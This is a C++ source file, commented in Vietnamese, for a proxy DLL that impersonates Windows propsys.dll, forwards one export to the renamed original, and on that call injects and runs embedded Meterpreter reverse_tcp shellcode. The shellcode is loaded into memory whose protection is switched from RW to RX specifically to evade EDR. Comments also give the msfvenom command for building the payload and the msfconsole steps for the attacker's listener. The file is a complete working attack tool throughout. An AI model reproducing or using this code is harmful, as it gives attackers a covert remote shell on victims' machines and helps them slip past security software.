#include <windows.h>
#include <cstdio>
#include <cstring>
// TODO: Thêm header nếu cần cho exported functions
#include <propsys.h>
#include "forward.h"
// #pragma comment(lib, "xxx.lib")

// ============================================================
// METERPRETER PAYLOAD
// ============================================================
// Sinh shellcode bằng msfvenom:
//
//   msfvenom -p windows/x64/meterpreter/reverse_tcp \
//       LHOST=<attacker_ip> LPORT=4444 \
//       -f c -o shellcode.c
//
// Bên Kali/attacker, mở listener:
//
//   msfconsole
//   use exploit/multi/handler
//   set payload windows/x64/meterpreter/reverse_tcp
//   set LHOST <attacker_ip>
//   set LPORT 4444
//   exploit
//
// ============================================================

unsigned char shellcode[] =
"\xfc\x48\x83\xe4\xf0\xe8\xcc\x00\x00\x00\x41\x51\x41\x50"
"\x52\x48\x31\xd2\x51\x56\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x41\xb9\xb8\x32\x12\xd6\x48\x0f\xb7"
"\x4a\x48\x48\x8b\x72\x50\x48\x31\xc0\xac\x3c\x61\x7c\x02"
"\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51"
"\x48\x8b\x52\x20\x8b\x42\x3c\x48\x01\xd0\x66\x81\x78\x18"
"\x0b\x02\x0f\x85\x6f\x00\x00\x00\x8b\x80\x88\x00\x00\x00"
"\x48\x85\xc0\x74\x64\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b"
"\x40\x20\x49\x01\xd0\xe3\x53\x44\x8b\x4c\x24\x08\x48\xff"
"\xc9\x41\x8b\x34\x88\x48\x01\xd6\x48\x31\xc0\xac\x41\xc1"
"\xc9\x0d\x41\x01\xc1\x38\xe0\x75\xf1\x45\x39\xd1\x75\xdb"
"\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c\x48\x44"
"\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x41\x58\x41\x58"
"\x5e\x59\x48\x01\xd0\x5a\x41\x58\x41\x59\x41\x5a\x48\x83"
"\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b\x12\xe9"
"\x4b\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33\x32\x00"
"\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00\x00\x49"
"\x89\xe5\x49\xbc\x02\x00\x11\x5c\xc0\xa8\x01\x01\x41\x54"
"\x49\x89\xe4\x4c\x89\xf1\x41\xba\x2d\x9f\x35\x0d\xff\xd5"
"\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x3a\x0f\xb3"
"\x41\xff\xd5\x6a\x0a\x41\x5e\x50\x50\x4d\x31\xc9\x4d\x31"
"\xc0\x48\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41"
"\xba\xfb\x9e\x26\x22\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58"
"\x4c\x89\xe2\x48\x89\xf9\x41\xba\xc1\xae\xfa\x7b\xff\xd5"
"\x85\xc0\x74\x0a\x49\xff\xce\x75\xe5\xe8\x93\x00\x00\x00"
"\x48\x83\xec\x10\x48\x89\xe2\x4d\x31\xc9\x6a\x04\x41\x58"
"\x48\x89\xf9\x41\xba\x97\xed\x8b\x19\xff\xd5\x83\xf8\x00"
"\x7e\x55\x48\x83\xc4\x20\x5e\x89\xf6\x6a\x40\x41\x59\x68"
"\x00\x10\x00\x00\x41\x58\x48\x89\xf2\x48\x31\xc9\x41\xba"
"\x38\xcc\x62\xeb\xff\xd5\x48\x89\xc3\x49\x89\xc7\x4d\x31"
"\xc9\x49\x89\xf0\x48\x89\xda\x48\x89\xf9\x41\xba\x97\xed"
"\x8b\x19\xff\xd5\x83\xf8\x00\x7d\x28\x58\x41\x57\x59\x68"
"\x00\x40\x00\x00\x41\x58\x6a\x00\x5a\x41\xba\x49\x6b\x37"
"\x65\xff\xd5\x57\x59\x41\xba\xfd\x68\xd2\x49\xff\xd5\x49"
"\xff\xce\xe9\x3c\xff\xff\xff\x48\x01\xc3\x48\x29\xc6\x48"
"\x85\xf6\x75\xb4\x41\xff\xe7\x58\x6a\x00\x59\xbb\x01\x00"
"\xde\x61\x41\x89\xda\xff\xd5";
                                   



SIZE_T shellcodeSize = sizeof(shellcode);

static BOOL g_bPayloadExecuted = FALSE;

// ============================================================
// PAYLOAD EXECUTION — Inject shellcode vào memory và chạy
// ============================================================
DWORD WINAPI PayloadThread(LPVOID lpParam) {

    PVOID pExecMem      = NULL;
    DWORD dwOldProtect  = 0;

    // Bước 1: Cấp phát vùng nhớ RW
    pExecMem = VirtualAlloc(NULL, shellcodeSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pExecMem) return 1;

    // Bước 2: Copy shellcode vào vùng nhớ
    memcpy(pExecMem, shellcode, shellcodeSize);

    // Bước 3: Đổi permission RW → RX (tránh RWX bị EDR detect)
    if (!VirtualProtect(pExecMem, shellcodeSize,
        PAGE_EXECUTE_READ, &dwOldProtect)) {
        VirtualFree(pExecMem, 0, MEM_RELEASE);
        return 1;
    }

    // Bước 4: Chạy shellcode — cast thành function pointer rồi gọi
    auto execShellcode = reinterpret_cast<void(*)()>(pExecMem);
    execShellcode();

    // Cleanup (thường không tới đây vì Meterpreter chiếm thread)
    VirtualFree(pExecMem, 0, MEM_RELEASE);
    return 0;
}

void RunPayload() {
    if (!g_bPayloadExecuted) {
        g_bPayloadExecuted = TRUE;
        HANDLE hThread = CreateThread(nullptr, 0, PayloadThread, nullptr, 0, nullptr);
        if (hThread) CloseHandle(hThread);
    }
}

// ============================================================
// HELPER: Load DLL gốc (propsys_orig.dll cùng thư mục)
// ============================================================
// QUAN TRỌNG: Phải load "propsys_orig.dll" chứ KHÔNG PHẢI "propsys.dll"
// Vì fake DLL tên propsys.dll đã loaded → LoadLibrary("propsys.dll")
// sẽ trả về handle của chính fake DLL → infinite recursion → crash!
HMODULE GetLegitDll() {
    static HMODULE hLegit = nullptr;
    if (!hLegit) {
        hLegit = LoadLibraryA("propsys_orig.dll");
    }
    return hLegit;
}

using PSCreateMemoryPropertyStore_t = HRESULT (STDMETHODCALLTYPE*)(REFIID, void**);

extern "C" __declspec(dllexport)
HRESULT STDMETHODCALLTYPE PSCreateMemoryPropertyStore(REFIID riid, void** ppv)
{
    RunPayload();

    HMODULE hLegit = GetLegitDll();
    if (!hLegit) return E_FAIL;

    auto pOriginal = reinterpret_cast<PSCreateMemoryPropertyStore_t>(
        GetProcAddress(hLegit, "PSCreateMemoryPropertyStore"));
    if (!pOriginal) return E_FAIL;

    return pOriginal(riid, ppv);
}


// ============================================================
// DLLMAIN
// ============================================================
BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason) {
        case DLL_PROCESS_ATTACH:
            DisableThreadLibraryCalls(hModule);

            // Template B hoặc C: Uncomment dòng dưới
            // Template A: KHÔNG uncomment (payload chạy trong hàm export)
            // RunPayload();

            break;
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}